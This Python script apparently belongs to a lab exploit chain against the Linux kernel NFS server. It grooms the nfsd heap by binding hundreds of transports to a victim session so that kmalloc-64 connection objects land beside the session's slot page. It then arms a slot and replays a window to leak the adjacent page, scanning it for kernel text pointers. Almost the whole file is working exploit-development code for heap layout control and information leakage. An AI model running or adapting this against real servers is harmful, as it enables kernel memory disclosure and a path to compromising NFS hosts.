#!/usr/bin/env python3
"""prebind2_probe: force page+1 to be a kmalloc-64 conn page.

Recipe: fill96 -> guard session (callback probe done) -> connect N transports
-> (optionally BIND them to the guard session so the server has accepted them
and allocated their xprt/filp BEFORE the slot page) -> CREATE the victim on the
control socket -> BIND the same transports to the victim.  After the slot page
X the only allocations are the N nfsd4_conn chunks (kmalloc-64); once the
cache's free objects run out the first fresh k64 slab page should land at X+1.

Root + TF_KC=1 (instrumentation only).
Env: PB_N, PB_SLEEP, PB_WARM (0/1), PB_GUARD (0/1), PB_ARM (0/1).
"""
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
N = int(os.environ.get("PB_N", "512"))
SLEEP = float(os.environ.get("PB_SLEEP", "2"))
WARM = os.environ.get("PB_WARM", "0") in ("1", "yes", "true")
GUARD = os.environ.get("PB_GUARD", "1") in ("1", "yes", "true")
ARM = os.environ.get("PB_ARM", "1") in ("1", "yes", "true")
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402

K = T.KCX
CACHED, SLOTS = 100, 42


def pinfo(pg):
    p = K.page(pg) or {}
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        mem = b""
    nconn = sum(1 for o in range(0, len(mem) - 0x40 + 1, 0x40)
                if C2.is_conn(mem, o) is not None)
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <= struct.unpack_from("<Q", mem, i)[0]
                < 0xFFFFFF0000000000)
    return p, nconn, canon, sum(1 for b in mem if b)


def bind(cx, sid):
    st, body, _f = cx.call(Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid
                                           + Z.p32(1) + Z.p32(0)]),
                           label="bind")
    ops = Z.walk(body)[1]
    return bool(st == Z.E_OK and ops and not ops[0][1])


def main():
    ch = T._new_chain()
    ch.fill96(n=int(os.environ.get("PB_FILL", "96")), why="pb2")
    guard = None
    if GUARD:
        guard, _c, _r = ch.cn.create_session(CACHED, SLOTS, "guard")
        print("[pb2] guard %s" % guard.hex()[:12], flush=True)
    pre = T._s1_pre_conns(ch, N)
    print("[pb2] connected %d transport(s)" % len(pre), flush=True)
    if SLEEP:
        time.sleep(SLEEP)
    if WARM and guard is not None:
        made = sum(1 for c in pre if bind(c, guard))
        print("[pb2] warmed %d/%d to guard" % (made, len(pre)), flush=True)
    if os.environ.get("PB_BARE", "0") in ("1", "yes", "true"):
        sid, cached, reqs = ch.cn.create_session(CACHED, SLOTS, "victim")
    else:
        sid, cached, reqs = ch.new_slot_session(CACHED, SLOTS, "victim")
    print("[pb2] victim %s cached=%d reqs=%d" % (sid.hex()[:12], cached, reqs),
          flush=True)
    made = 0
    for c in pre:
        if bind(c, sid):
            made += 1
            ch.socks.append(c)
        else:
            c.close()
    print("[pb2] bound %d/%d to victim" % (made, len(pre)), flush=True)
    ch.prime_null(sid, SLOTS)
    ch.succm[sid] = {i: None for i in range(SLOTS)}
    ch.pairs[sid] = []
    found = ch.discover(sid, SLOTS, ch.succm[sid])
    print("[pb2] discovery pairs=%d" % found, flush=True)
    sl = K.sess(sid)
    if not sl:
        print("[pb2] session not in kcore", flush=True)
        return 1
    slots = [K.q(sl + 176 + 8 * i) for i in range(SLOTS)]
    X = slots[0] & ~0xFFF
    print("[pb2] X=%#x pages=%d" %
          (X, len({a & ~0xFFF for a in slots})), flush=True)
    for d in (-1, 0, 1, 2, 3):
        p, nc, ca, nz = pinfo(X + d * 0x1000)
        print("[pb2] X%+d %#x %r conns=%d canon=%d nz=%d" %
              (d, X + d * 0x1000, p, nc, ca, nz), flush=True)
    if ARM:
        off, blob, info = T.wire_map(ch, sid, SLOTS)
        if not off:
            print("[pb2] no wire map %r" % (info,), flush=True)
            return 1
        ch.map_offsets(sid, off)
        idx = {o: i for i, o in off.items()}
        w0, t0 = idx.get(0xF00), idx.get(0xF60)
        ch.arm_candidate(sid, w0)
        blob, full = T.replay_window(ch, sid, t0, label="pb2win")
        p1 = blob[89:]
        print("[pb2] leak page1 conns=%d text=%d nz=%d" %
              (sum(1 for o in range(0, len(p1) - 0x40 + 1, 0x40)
                   if C2.is_conn(p1, o) is not None),
               sum(1 for i in range(0, len(p1) - 8, 8)
                   if 0xFFFFFFFF80000000 <= struct.unpack_from("<Q", p1, i)[0]
                   < 0xFFFFFFFFC0000000),
               sum(1 for b in p1 if b)), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
